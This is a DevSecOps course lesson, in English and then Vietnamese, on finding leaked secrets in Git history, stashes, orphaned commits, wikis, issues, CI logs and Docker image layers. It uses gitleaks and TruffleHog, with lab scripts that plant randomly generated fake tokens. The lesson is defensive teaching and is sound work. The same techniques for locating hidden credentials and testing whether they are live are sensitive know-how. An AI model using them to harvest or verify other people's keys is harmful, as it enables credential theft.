  console.log(&#96;&#92;n--- máy quét thoát &#36;{code}&#92;n&#36;{r.stdout.trim()}&#92;n=&gt; kiểm kê thoát &#36;{r.status}&#96;);
  if (code === '0') {
    const list = fs.readFileSync(out, 'utf8');
    console.log(list.trim());
    const leaked = secrets.filter((s) =&gt; (list + r.stdout + r.stderr).includes(s)).length;
    console.log(&#96;số bí mật lọt vào tệp ra hoặc màn hình: &#36;{leaked}&#96;);
  }
}</code></pre>
<pre><code class="language-bash">chmod +x dso23/kiem-ke.sh   # Windows: run inside WSL
node dso23/10-thu-kiem-ke.mjs</code></pre>
<div class="out">BẢN GIẢ (không phải TruffleHog thật)

--- máy quét thoát 0
cần xem: 2 · đã có kết luận trong sổ: 1 · dòng không đọc được: 0
=&gt; kiểm kê thoát 0
{"status":"unverified","detector":"Postgres","commit":"a1b2c3d","file":".env","line":1}
{"status":"unverified","detector":"LabFlowIotKey","commit":"a1b2c3d","file":"sensor.js","line":1}
số bí mật lọt vào tệp ra hoặc màn hình: 0

--- máy quét thoát 1
cần xem: 2 · đã có kết luận trong sổ: 1 · dòng không đọc được: 0
KIỂM KÊ HỎNG: đừng coi danh sách là đầy đủ
=&gt; kiểm kê thoát 2</div>
<p>Reading it: 3 findings in, 1 already concluded, 2 left to review, and no secret string leaked out (the last line counts leaks). When the scanner breaks, the inventory exits 2 even though it read some lines. On a real repository:</p>
<pre><code class="language-bash">echo '[]' &gt; so-ket-luan.json     # first time: empty ledger
./dso23/kiem-ke.sh REPO_DIR so-ket-luan.json can-xem.jsonl</code></pre>
<div class="callout warn"><p><strong>Not run with real TruffleHog — on your machine you should see:</strong> <code>can-xem.jsonl</code> with the commit and file of each finding, and no <code>Raw</code> field. The JSON field names follow the v3.100.1 source; if your version differs, the script counts unreadable lines and reports failure. <strong>Done when</strong> a committed fake <code>lf_live_…</code> key appears in the file under detector <code>LabFlowIotKey</code>.</p></div>
<p>The filtered list still points the way to secrets. Do not print it into a CI log or upload it as an artifact, especially for a public repository. This run does verify, so the cautions under "Verification is an action" still apply.</p>

<h3>Outside the source code: wiki, issues, images</h3>
<p>People paste keys into places that "are not code": a wiki page about deployment, an issue comment with an error log, a Docker image. Scanning the code repository never touches them. The demo below uses real gitleaks; the issue JSON and image layers are home-made data, with no call to GitHub or Docker. Its labels mean: code repo scan, wiki repo scan, issue text scan; final filesystem inside the container; image package without opening archives, and with archive depth 2.</p>
<p>📄 <code>dso23/05-ngoai-ma-nguon.mjs</code></p>
<pre><code class="language-javascript">// Three places OUTSIDE the code repo: wiki, issues, image. REAL gitleaks; issue data and layers are home-made.
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { repo, leaks, fakeToken } from './lib.mjs';

console.log('== 1. Wiki là một kho git RIÊNG');
const code = repo('app'); code.write('app.js', 'export default 1;&#92;n'); code.commit('init');
const wiki = repo('app.wiki');
wiki.write('Deploy.md', &#96;curl -H "Authorization: token &#36;{fakeToken()}" ...&#92;n&#96;); wiki.commit('deploy notes');
wiki.write('Deploy.md', 'Xem token trong kho bi mat.&#92;n'); wiki.commit('remove token');
console.log(&#96;quét kho mã        : &#36;{leaks(code.dir, ['git', '.']).length}&#96;);
console.log(&#96;quét kho wiki      : &#36;{leaks(wiki.dir, ['git', '.']).map((f) =&gt; f.RuleID).sort().join(', ')}&#96;);

console.log('&#92;n== 2. Issue và bình luận (JSON mẫu tự dựng, giống thứ API trả về)');
const issues = [{ number: 12, body: 'Upload anh bi loi 401', comments: [
  { body: 'Minh cung bi' },
  { body: &#96;Log cua minh:&#92;nGITHUB_TOKEN=&#36;{fakeToken()}&#92;nError 401&#96; },
] }];
const text = issues.flatMap((i) =&gt; [i.body, ...i.comments.map((c) =&gt; c.body)]).join('&#92;n&#92;n');
console.log(&#96;quét kho mã        : &#36;{leaks(code.dir, ['git', '.']).length}&#96;);
console.log(&#96;quét chữ của issue : &#36;{leaks(code.dir, ['stdin'], text).length}&#96;);

console.log('&#92;n== 3. Image: xoá ở lớp sau không gỡ khỏi lớp trước (cấu trúc lớp tự dựng, không dùng Docker)');
const img = path.resolve('tmp/dso23/image');
fs.rmSync(img, { recursive: true, force: true });
const put = (rel, data) =&gt; { const p = path.join(img, rel); fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, data); };
const tar = (layer) =&gt; {
  const r = spawnSync('tar', ['-cf', &#96;&#36;{layer}.tar&#96;, '-C', layer, '.'], { cwd: path.join(img, 'work'), env: { ...process.env, COPYFILE_DISABLE: '1' } });
  if (r.status !== 0) throw new Error('tar lỗi');
  fs.mkdirSync(path.join(img, 'saved'), { recursive: true });
  fs.renameSync(path.join(img, 'work', &#96;&#36;{layer}.tar&#96;), path.join(img, 'saved', &#96;&#36;{layer}.tar&#96;));
};
put('work/layer1/app/.env', &#96;GITHUB_TOKEN=&#36;{fakeToken()}&#92;n&#96;);   // COPY . .
put('work/layer2/app/.wh..env', '');                              // RUN rm .env  → "whiteout" file
put('work/layer2/app/server.js', 'console.log("ok");&#92;n');
tar('layer1'); tar('layer2');
put('saved/config.json', JSON.stringify({ config: { Env: [&#96;NPM_TOKEN=&#36;{fakeToken()}&#96;] } })); // ENV in the Dockerfile
put('rootfs/app/server.js', 'console.log("ok");&#92;n');             // what you see inside the container

console.log(&#96;hệ tệp cuối cùng trong container     : &#36;{leaks(img, ['dir', 'rootfs']).length}&#96;);
console.log(&#96;gói image, không mở tệp nén          : &#36;{leaks(img, ['dir', 'saved']).map((f) =&gt; path.basename(f.File)).join(', ') || 0}&#96;);
const deep = leaks(img, ['dir', 'saved', '--max-archive-depth=2']).map((f) =&gt; f.File.replace(/^saved&#92;//, '')).sort();
console.log(&#96;gói image, --max-archive-depth=2     : &#36;{deep.join(', ')}&#96;);</code></pre>
<pre><code class="language-bash">node dso23/05-ngoai-ma-nguon.mjs</code></pre>
<div class="out">== 1. Wiki là một kho git RIÊNG
quét kho mã        : 0
quét kho wiki      : curl-auth-header, github-pat

== 2. Issue và bình luận (JSON mẫu tự dựng, giống thứ API trả về)
quét kho mã        : 0
quét chữ của issue : 1

== 3. Image: xoá ở lớp sau không gỡ khỏi lớp trước (cấu trúc lớp tự dựng, không dùng Docker)
hệ tệp cuối cùng trong container     : 0
gói image, không mở tệp nén          : config.json
gói image, --max-archive-depth=2     : config.json, layer1.tar!app/.env</div>
<p>A GitHub <strong>wiki</strong> is a separate Git repository (suffix <code>.wiki.git</code>) with its own history; editing a page does not remove the old version. The two rule names above are the same token caught by two rules.</p>
<p><strong>Issues and pull requests:</strong> editing a comment is not enough. GitHub's documentation says anyone with read access can view a comment's edit history; only the author or someone with write access can delete a revision from it. And even after deleting, the key still has to be revoked.</p>
<p>An <strong>image</strong> is made of <strong>layers</strong> (stacked sets of files). Deleting a file in a later layer only adds a marker file named <code>.wh.…</code> (a whiteout); the content stays in the earlier layer. A value set with <code>ENV</code> lives in the image configuration, not in any file inside the container.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Image configuration</span><span class="lz-v">ENV NPM_TOKEN=… is readable without running a container.</span></div><div class="lz-layer"><span class="lz-k">Layer 2: RUN rm .env</span><span class="lz-v">Holds only the <code>.wh..env</code> marker.</span></div><div class="lz-layer"><span class="lz-k">Layer 1: COPY . .</span><span class="lz-v">Still holds <code>.env</code>, intact.</span></div></div>
<p><strong>Reading the three result lines of part 3.</strong> One home-made image, three ways of looking:</p>
<table><thead><tr><th>Output line</th><th>What the scanner looks at</th><th>What the result means</th></tr></thead><tbody><tr><td>final filesystem in the container: <code>0</code></td><td>Only the files you see inside the container.</td><td>Falsely clean: <code>.env</code> is hidden but still in layer 1.</td></tr><tr><td>archives not opened: <code>config.json</code></td><td>Loose files in the package; <code>layer1.tar</code> stays closed.</td><td>Only the token set with <code>ENV</code> is caught.</td></tr><tr><td><code>--max-archive-depth=2</code>: also <code>layer1.tar!app/.env</code></td><td>Goes inside the tar files.</td><td>Finds the "deleted" <code>.env</code>. The <code>!</code> separates the tar's name from the path inside it.</td></tr></tbody></table>
<p>By default gitleaks <strong>does not open archives</strong> (depth 0). <code>--max-archive-depth</code> lets it go that many nested levels in, like opening boxes inside boxes. In this home-made package the layer tars sit directly in a folder, so depth 1 would already do. A <code>docker save</code> file is a tar containing layer tars, two levels, which is why the lesson uses 2.</p>
<p>The defence is to keep secrets out of images: list <code>.env</code> in <code>.dockerignore</code>, and when the build needs a key use a secret mount (<code>RUN --mount=type=secret,…</code>) rather than <code>ARG</code> or <code>ENV</code>. The matching TruffleHog commands for the three sources:</p>
<pre><code class="language-bash"># wiki: clone it separately, then scan it like any repo
git clone https://github.com/OWNER/REPO.wiki.git
trufflehog git file://REPO.wiki --results=verified,unknown

# repo + wiki + issue and PR descriptions and comments (needs a READ-ONLY token in GITHUB_TOKEN)
trufflehog github --repo=https://github.com/OWNER/REPO &#92;
  --include-wikis --issue-comments --pr-comments --results=verified,unknown

# image: from a registry, from the local Docker daemon, or a tar file from docker save
trufflehog docker --image ghcr.io/OWNER/APP:1.4.0 --results=verified,unknown
trufflehog docker --image docker://APP:1.4.0 --results=verified,unknown
trufflehog docker --image file://app.tar --results=verified,unknown</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no TruffleHog and uses neither Docker nor a GitHub account) — on your machine you should see:</strong> results naming their source (a file in the wiki, an issue link, or an image layer). Replace <code>OWNER/REPO</code> only with things of your own. <strong>Done when</strong> a <em>fake</em> key pasted into an issue of a private test repo shows up once you add <code>unverified</code> to <code>--results</code>.</p></div>
<p>The README also has <code>trufflehog github-experimental --repo … --object-discovery</code> to enumerate deleted or hidden commits on GitHub. It is marked alpha, and can take from 20 minutes to a few hours depending on repository size. Use it for incident investigation, not as a gate.</p>
<p>Another "other place" is the <strong>CI log</strong>. In March 2025 the <code>tj-actions/changed-files</code> action had code injected that exposed secrets in logs (CVE-2025-30066). Two lessons for us: pin actions by SHA (<a href="/courses/devsecops/learn?lessonSlug=dso-8-2-ghim-action">lesson 8.2</a>), and when such an incident happens, old logs are also a place to search.</p>

<h3>After the scan: order of work, without leaking again</h3>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">verified</div><div class="lz-nsub">Tell the owner, revoke and reissue, then read the usage logs.</div></div></div><div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">unknown</div><div class="lz-nsub">Rescan; if still unclear, ask the owner or treat it as alive.</div></div></div><div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">suspicious unverified</div><div class="lz-nsub">Database passwords, private keys, connection strings: a person reads the context and decides.</div></div></div><div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Record the conclusion</div><div class="lz-nsub">Sample strings, revoked keys: write reason, date, expiry. Writing it down does not make the scanner skip it; something must filter.</div></div></div></div>
<p>A scan report is a fresh copy of every secret. The <code>--json</code> output has a <code>Raw</code> field. Do not upload it as an artifact (a file attached to a CI run) and do not paste it into a ticket; record the detector name, file, commit and a few leading characters such as <code>lf_live_****</code>.</p>

<h3>How companies do it</h3>
<ul><li><strong>A DevOps intern's first week:</strong> typically there is already a scan job. The task: read why it is red, find the key's owner, and never delete commits or force-push on your own.</li><li><strong>Two tiers:</strong> the PR gate blocks new secrets; the scheduled scan opens tickets for old debt, with a deadline based on severity.</li><li>A <strong>security champion</strong> (the team's security contact) takes the unverified queue; every exception has a reason, an approver and an expiry date.</li><li><strong>On project handover or before publishing a repo:</strong> scan the full history once and keep a record with keys masked. Customers with a security checklist often ask for exactly this evidence.</li><li><strong>Least privilege:</strong> the scan token is read-only; the scan job holds no deploy secrets.</li></ul>

<h3>cuongthai.com today, and when one VPS plus a script is enough</h3>
<div class="note-ct"><p>cuongthai.com runs on one VPS with Docker Compose, images are built on the home machine and pushed to GHCR, GitHub Actions only runs lint and typecheck, and secrets sit in a <code>.env</code> file on the VPS. The first things worth doing need no new infrastructure: scan the full history by hand once, check <code>.dockerignore</code>, scan the image before pushing it. One person and few repos: a script run by hand each week or one scheduled workflow is enough. A findings platform, organisation-wide scanning and automatic issue scanning only pay off with many people and many repos.</p></div>

<h3>What interviewers ask</h3>
<p><strong>(Intern/Fresher) You deleted the file with the key and committed. What is left to do?</strong><br>Sample answer: the key is still in the old commit and every copy; I tell the person responsible, revoke it and issue a new one, check usage logs, and only then consider cleaning history. <em>Follow-up:</em> why is a force-push not enough? (forks, clones, pull requests, cached views). <em>Common mistake:</em> starting with <code>git filter-repo</code>.</p>
<p><strong>(Intern/Fresher) How do verified and unverified differ?</strong><br>Sample answer: verified means it was tried against the service and still works; unverified means it matched a pattern but could not be confirmed. <em>Follow-up:</em> why can unverified still be dangerous? <em>Common mistake:</em> "unverified means false positive".</p>
<p><strong>(1–2 years) Design secret scanning for a repository several years old.</strong><br>Sample answer: a hook for early feedback; a PR gate over new commits; a scheduled full-history scan with verified first; old debt with owners, recorded in a gitleaks baseline (<code>--baseline-path</code>) or, for TruffleHog, in a ledger I filter on myself by detector, commit and file (the scanner remembers nothing); a periodic inventory including <code>unverified</code>; separate the "broken" exit code from "clean". <em>Follow-up:</em> why not gate PRs on the whole history? <em>Common mistake:</em> listing tool names without saying who handles results.</p>
<p><strong>(3+ years) What are the risks of enabling verification in CI?</strong><br>Sample answer: secrets are sent out to be tried; detector config or a workflow editable by a PR can change the receiver; service errors produce unknown; some keys may not be tried under contract. <em>Follow-up:</em> how do you lock that config? (Required review only blocks the merge, not the <code>pull_request</code> run already under way; to block at run time keep the job definition out of the PR's reach, for example a required workflow through an organisation ruleset, or verify only on protected branches with PR runs using a <code>--no-verification</code> the PR cannot change.) <em>Common mistake:</em> assuming a scanner only reads and is therefore harmless.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol><li>Run <code>01-lich-su.mjs</code> and explain every <code>-</code> yourself before rereading the explanation.</li><li>In <code>01-lich-su.mjs</code>, just before the <code>const places</code> line, add <code>r.git('tag', 'old-spike', 'stash@{0}');</code> and run again. Note how the <code>stashed.js</code> row changes in the <code>git (clone)</code> column, and why.</li><li>Run <code>03-xac-thuc.mjs</code>. Make the provider return <code>429</code> instead of <code>503</code> and predict the table before running.</li><li>On your own repository: <code>gitleaks git . --redact</code>, and pipe <code>git log --all --format=%B</code> into <code>gitleaks stdin --redact</code>. If there is a real finding, revoke first.</li><li>If you installed TruffleHog: first remove the tag line added in step 2, run <code>node dso23/01-lich-su.mjs</code> again, and only then scan (the old repo may have lost 2 tokens to <code>02-moi-object.mjs</code>). Run the <code>--no-verification --no-update</code> command on <code>tmp/dso23/labflow</code> and build a six-row table as in step 1.</li></ol><p><strong>Done when:</strong> in step 2 the <code>git (clone)</code> cell for <code>stashed.js</code> changes from <code>-</code> to <code>THẤY</code>; in step 3 the printed table matches your prediction; in step 4 you have two scan results (even "nothing found") recorded with the date.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid"><div class="kv"><span class="k">History scan</span><span class="v">Searching every committed change for secrets, not only current files.</span></div><div class="kv"><span class="k">Detector</span><span class="v">The part of a scanner that recognises one kind of key, possibly with verification.</span></div><div class="kv"><span class="k">Verified</span><span class="v">The key was tried against its service and still works.</span></div><div class="kv"><span class="k">Unknown</span><span class="v">The verification step hit an error.</span></div><div class="kv"><span class="k">Webhook</span><span class="v">A URL a tool sends HTTP requests to.</span></div><div class="kv"><span class="k">Image layer</span><span class="v">One level of file changes; a later one can hide but not erase an earlier one.</span></div><div class="kv"><span class="k">Exit code</span><span class="v">The number a program returns; CI uses it to go green or red.</span></div></div>

<h3>📌 Summary</h3>
<ul><li>A secret in an old commit, another branch or a stash is still a secret; scanning current files misses it.</li><li>Every scan command has its own scope: commit messages, orphaned commits, wikis, issues and images must each be asked about.</li><li>Verification sets priority; unverified and unknown do not mean safe.</li><li>A gate must separate clean, secret found and scanner broken; remember <code>--fail</code> and full history.</li><li>Verification sends secrets out: scan only what you are allowed to, and lock the config that chooses the destination.</li><li>Once found, revoke first, and do not turn the scan report into a new leaked copy.</li></ul>
<a class="link-card" href="https://github.com/trufflesecurity/trufflehog" target="_blank" rel="noopener">
  <span class="lc-ico">🐷</span>
  <span class="lc-body"><span class="lc-title">TruffleHog — README</span><span class="lc-sub">Installation, scan sources, result types, exit codes, the GitHub Action, custom detectors.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">gitleaks — README</span><span class="lc-sub">The git, dir and stdin commands and the --max-archive-depth flag.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/removing-sensitive-data-from-a-repository" target="_blank" rel="noopener">
  <span class="lc-ico">🧹</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Removing sensitive data</span><span class="lc-sub">Why you revoke first, and where old commits survive a history rewrite.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/communities/moderating-comments-and-conversations/tracking-changes-in-a-comment" target="_blank" rel="noopener">
  <span class="lc-ico">📝</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Tracking changes in a comment</span><span class="lc-sub">Who can view a comment edit history and who can delete a revision.</span></span>
</a>
<a class="link-card" href="https://docs.docker.com/build/building/secrets/" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">Docker Docs — Build secrets</span><span class="lc-sub">Secret mounts instead of ARG/ENV when a build needs a key.</span></span>
</a>
<a class="link-card" href="https://github.com/opencontainers/image-spec/blob/main/layer.md" target="_blank" rel="noopener">
  <span class="lc-ico">🧱</span>
  <span class="lc-body"><span class="lc-title">OCI image spec — Layers</span><span class="lc-sub">How layers stack and how whiteout files hide lower-layer files.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">GHSA-mrrh-fwg8-r2c3 — tj-actions/changed-files</span><span class="lc-sub">The advisory on the action whose injected code exposed secrets in CI logs.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 2 · Bài 2.3 · Quét lịch sử và xác thực bí mật</span>
<h2>Xoá tệp không xoá được bí mật, và "không có kết quả đã xác thực" không có nghĩa là sạch</h2>
<p class="lead">Hook ở bài 2.2 chỉ đọc phần bạn <em>sắp</em> commit. Bài này đi ngược về quá khứ và đi ra ngoài mã nguồn: quét <strong>lịch sử Git</strong>, wiki, issue, image, rồi dùng <strong>TruffleHog</strong> để hỏi thẳng nhà cung cấp xem khoá còn sống không. Học xong bạn chọn được lệnh quét đúng phạm vi, đọc được ba loại kết quả, và dựng được một lượt quét định kỳ không "xanh giả".</p>

<h3>Phần đã học, và phần bài này đi tiếp</h3>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a> và <a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">Web Security 7.2</a>: bí mật đã đẩy lên là đã lộ; xoay (đổi) khoá trước, viết lại lịch sử sau. Lệnh tìm thủ công theo chuỗi (pickaxe) ở <a href="/courses/git/learn?lessonSlug=git-2-3-blame-va-pickaxe">Git 2.3</a>. Bài này không dạy lại việc dọn lịch sử.</p></div>
<p>Việc mới ở đây là <strong>tìm cho đủ</strong> và <strong>phân loại cho đúng</strong>. Hãy tưởng tượng bạn từng viết mật khẩu két lên bảng tin công ty rồi lau đi. Bảng giờ sạch, nhưng ai đã chụp ảnh thì vẫn còn. Git chụp ảnh mọi lần commit, và mỗi bản clone mang theo cả album.</p>
<div class="kv-grid"><div class="kv"><span class="k">Ref (con trỏ có tên)</span><span class="v">Nhánh, tag, stash: những cái tên trỏ vào một commit.</span></div><div class="kv"><span class="k">Object (đối tượng git)</span><span class="v">Thứ Git thật sự lưu: nội dung tệp (blob), thư mục (tree), commit, tag.</span></div><div class="kv"><span class="k">Commit mồ côi (unreachable)</span><span class="v">Commit không còn ref nào trỏ tới, nhưng có thể vẫn nằm trong kho.</span></div><div class="kv"><span class="k">Xác thực (verification)</span><span class="v">Máy quét thử dùng khoá tìm được với nhà cung cấp để biết nó còn hiệu lực không.</span></div></div>

<h3>Commit cũ vẫn là bí mật: một khoá đi qua những đâu</h3>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Thứ Hai</span><span class="lz-t">Commit khoá</span><span class="lz-d">Một bạn trong nhóm LabFlow dán khoá vào <code>uploader.js</code> và đẩy lên.</span></div><div class="lz-step"><span class="lz-k">Thứ Hai, 5 phút sau</span><span class="lz-t">Xoá và commit lại</span><span class="lz-d">Tệp hiện tại sạch. Commit cũ còn nguyên nội dung.</span></div><div class="lz-step"><span class="lz-k">Cả tuần</span><span class="lz-t">Bản sao toả đi</span><span class="lz-d">Đồng nghiệp pull, CI clone, ai đó fork. Mỗi nơi giữ commit cũ.</span></div><div class="lz-step"><span class="lz-k">Vài tháng sau</span><span class="lz-t">Repo được công khai</span><span class="lz-d">Đưa đồ án lên làm hồ sơ xin việc. Lịch sử công khai theo.</span></div></div>
<p><strong>Nếu repo là riêng tư thì sao?</strong> Phạm vi người đọc hẹp hơn, nhưng không bằng không: mọi người có quyền đọc, mọi máy từng clone, mọi công cụ được cấp quyền đọc repo. Ở dự án outsourcing, người vào ra đội liên tục và họ đều đã clone.</p>

<h3>Chạy thử bước 1: sáu chỗ giấu, bốn kiểu quét</h3>
<p>Cần gitleaks 8.30.1, git và Node 22 từ <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">lab 0.1</a>. Tạo thư mục <code>dso23/</code>, chép các tệp bên dưới vào, và luôn chạy lệnh từ thư mục cha của nó. Mọi token đều <strong>giả</strong>, sinh ngẫu nhiên lúc chạy, nằm trong <code>tmp/dso23/</code>. Tệp dùng chung:</p>
<p>📄 <code>dso23/lib.mjs</code></p>
<pre><code class="language-javascript">// Đồ dùng chung: kho git tạm trong tmp/, token GIẢ sinh lúc chạy, git và gitleaks THẬT.
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { spawnSync } from 'node:child_process';

const ABC = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
export const rand = (n) =&gt; Array.from({ length: n }, () =&gt; ABC[crypto.randomInt(ABC.length)]).join('');
export const fakeToken = () =&gt; 'gh' + 'p_' + rand(36);

// Không đọc cấu hình git của máy bạn, để kết quả giống nhau trên mọi máy
const env = {
  ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1',
  GIT_AUTHOR_NAME: 'lab', GIT_AUTHOR_EMAIL: 'lab@example.invalid',
  GIT_COMMITTER_NAME: 'lab', GIT_COMMITTER_EMAIL: 'lab@example.invalid',
};
export const run = (cwd, cmd, args, input) =&gt; spawnSync(cmd, args, { cwd, env, input, encoding: 'utf8' });

export function repo(name) {
  const dir = path.resolve('tmp', 'dso23', name);
  fs.rmSync(dir, { recursive: true, force: true });
  fs.mkdirSync(dir, { recursive: true });
  const git = (...a) =&gt; {
    const r = run(dir, 'git', a);
    if (r.status !== 0) throw new Error(&#96;git &#36;{a.join(' ')}: &#36;{r.stderr}&#96;);
    return r.stdout.trim();
  };
  const write = (file, text) =&gt; fs.writeFileSync(path.join(dir, file), text);
  const commit = (message) =&gt; { git('add', '-A'); git('commit', '-qm', message); };
  git('init', '-q', '-b', 'main');
  return { dir, git, write, commit };
}

// Chạy gitleaks, trả danh sách phát hiện. Mã thoát: 0 = không thấy, 7 = thấy, khác = hỏng
export function leaks(cwd, args, input) {
  const r = run(cwd, 'gitleaks', [...args, '--redact', '--no-banner', '--exit-code', '7',
    '--log-level', 'error', '--report-format', 'json', '--report-path', '-'], input);
  if (![0, 7].includes(r.status)) throw new Error(&#96;gitleaks exit &#36;{r.status}: &#36;{r.stderr}&#96;);
  return JSON.parse(r.stdout || '[]');
}</code></pre>
<p>Kịch bản đầu tiên giấu sáu token ở sáu kiểu chỗ rồi quét theo bốn cách. <code>dir</code> đọc tệp trên đĩa. <code>git</code> đọc lịch sử qua <code>git log</code>. Cờ <code>--log-opts</code> chuyển tham số cho <code>git log</code>, ở đây giới hạn vào <code>HEAD</code> (nhánh đang đứng).</p>
<p>📄 <code>dso23/01-lich-su.mjs</code></p>
<pre><code class="language-javascript">// Sáu chỗ giấu token GIẢ trong một kho LabFlow, rồi hỏi: lệnh quét nào nhìn thấy chỗ nào?
import path from 'node:path';
import { repo, run, leaks, fakeToken } from './lib.mjs';

const r = repo('labflow');
const secretFile = (name) =&gt; r.write(name, &#96;export const TOKEN = "&#36;{fakeToken()}";&#92;n&#96;);

r.write('app.js', 'export const ok = true;&#92;n'); r.commit('init');

// 1) còn nguyên trong tệp hiện tại
secretFile('now.js'); r.commit('add deploy helper');
// 2) đã commit rồi xoá ở commit sau
secretFile('removed.js'); r.commit('add uploader');
r.git('rm', '-q', 'removed.js'); r.commit('remove uploader');
// 3) nằm trên nhánh khác, chưa merge
r.git('switch', '-qc', 'feature/iot'); secretFile('branch.js'); r.commit('iot draft'); r.git('switch', '-q', 'main');
// 4) dán vào LỜI NHẮN commit, không nằm trong tệp nào
r.write('note.txt', 'x&#92;n'); r.commit(&#96;debug with token &#36;{fakeToken()}&#96;);
// 5) nhánh đã bị xoá: commit chỉ còn trong reflog của máy này
r.git('switch', '-qc', 'tmp-spike'); secretFile('deleted-branch.js'); r.commit('spike'); r.git('switch', '-q', 'main');
r.git('branch', '-qD', 'tmp-spike');
// 6) git stash: cất tạm, không phải commit trên nhánh nào
secretFile('stashed.js'); r.git('add', 'stashed.js'); r.git('stash', 'push', '-q');

const places = ['now.js', 'removed.js', 'branch.js', 'commit message', 'deleted-branch.js', 'stashed.js'];
const files = (found) =&gt; new Set(found.map((f) =&gt; path.basename(f.File)));

const scans = {
  'dir': files(leaks(r.dir, ['dir', '.'])),
  'git HEAD': files(leaks(r.dir, ['git', '.', '--log-opts=HEAD'])),
  'git': files(leaks(r.dir, ['git', '.'])),
};
// Bản clone mới từ kho này (giống máy CI hoặc đồng nghiệp)
run(path.dirname(r.dir), 'git', ['clone', '-q', '--no-local', r.dir, 'labflow-clone']);
scans['git (clone)'] = files(leaks(path.join(path.dirname(r.dir), 'labflow-clone'), ['git', '.']));

const names = Object.keys(scans);
console.log('chỗ giấu'.padEnd(20) + names.map((n) =&gt; n.padEnd(13)).join(''));
for (const p of places) console.log(p.padEnd(20) + names.map((n) =&gt; (scans[n].has(p) ? 'THẤY' : '-').padEnd(13)).join(''));

// Hai thứ lệnh quét ở trên bỏ qua: đọc lời nhắn riêng, và hỏi git còn giữ commit mồ côi nào
const msg = leaks(r.dir, ['stdin'], r.git('log', '--branches', '--format=%B')).length;
console.log(&#96;&#92;ntoken tìm được trong lời nhắn commit (git log --format=%B | gitleaks stdin): &#36;{msg}&#96;);
const lost = r.git('fsck', '--unreachable', '--no-reflogs').split('&#92;n').filter((l) =&gt; l.includes(' commit ')).length;
console.log(&#96;commit không còn ref nào trỏ tới (git fsck --unreachable --no-reflogs): &#36;{lost}&#96;);</code></pre>
<pre><code class="language-bash">node dso23/01-lich-su.mjs</code></pre>
<div class="out">chỗ giấu            dir          git HEAD     git          git (clone)
now.js              THẤY         THẤY         THẤY         THẤY
removed.js          -            THẤY         THẤY         THẤY
branch.js           -            -            THẤY         THẤY
commit message      -            -            -            -
deleted-branch.js   -            -            -            -
stashed.js          -            -            THẤY         -

token tìm được trong lời nhắn commit (git log --format=%B | gitleaks stdin): 1
commit không còn ref nào trỏ tới (git fsck --unreachable --no-reflogs): 1</div>
<p>Đọc bảng theo cột. <code>dir</code> chỉ thấy tệp đang còn. <code>git HEAD</code> thấy thêm tệp đã xoá nhưng mù với nhánh khác. <code>git</code> không giới hạn (gitleaks 8.30.1 trên máy soạn) thấy cả nhánh khác lẫn stash. Bản clone mới không nhận stash của bạn.</p>
<p>Hai hàng toàn dấu <code>-</code> đáng nhớ nhất. Token trong <strong>lời nhắn commit</strong> không nằm trong phần thay đổi của tệp nào, nên phải đưa lời nhắn vào máy quét riêng bằng <code>gitleaks stdin</code> (đọc chữ từ đầu vào chuẩn). Token trên <strong>nhánh đã xoá</strong> thành commit mồ côi, không lệnh quét nào ở trên đi tới.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">gitleaks dir</span><span class="lz-v">Tệp trên đĩa, kể cả tệp chưa commit. Không có quá khứ.</span></div><div class="lz-layer"><span class="lz-k">git log của một nhánh</span><span class="lz-v">Quá khứ của nhánh đó. Đúng cho cổng PR, thiếu cho việc kiểm kê.</span></div><div class="lz-layer"><span class="lz-k">git log mọi ref</span><span class="lz-v">Mọi nhánh, tag đang có trong bản clone này.</span></div><div class="lz-layer"><span class="lz-k">mọi object</span><span class="lz-v">Cả thứ mồ côi, nhưng chỉ trong kho bạn đang đọc.</span></div><div class="lz-layer"><span class="lz-k">ngoài kho này</span><span class="lz-v">Fork, bản clone của người khác, wiki, issue, image, log CI.</span></div></div>

<h3>Chạy thử bước 2: thứ Git còn giữ ngoài nhánh và tag</h3>
<p>Đoạn dưới <strong>tự viết</strong>, không phải TruffleHog. Nó hỏi Git danh sách mọi object (<code>git cat-file --batch-all-objects</code>) rồi tìm trong từng cái. Sau đó nó dọn cục bộ để bạn thấy phạm vi của việc dọn.</p>
<p>📄 <code>dso23/02-moi-object.mjs</code></p>
<pre><code class="language-javascript">// TỰ VIẾT (không phải TruffleHog hay gitleaks): đọc MỌI object git đang giữ, kể cả object mồ côi.
// Chạy sau 01-lich-su.mjs (dùng lại kho tmp/dso23/labflow).
import path from 'node:path';
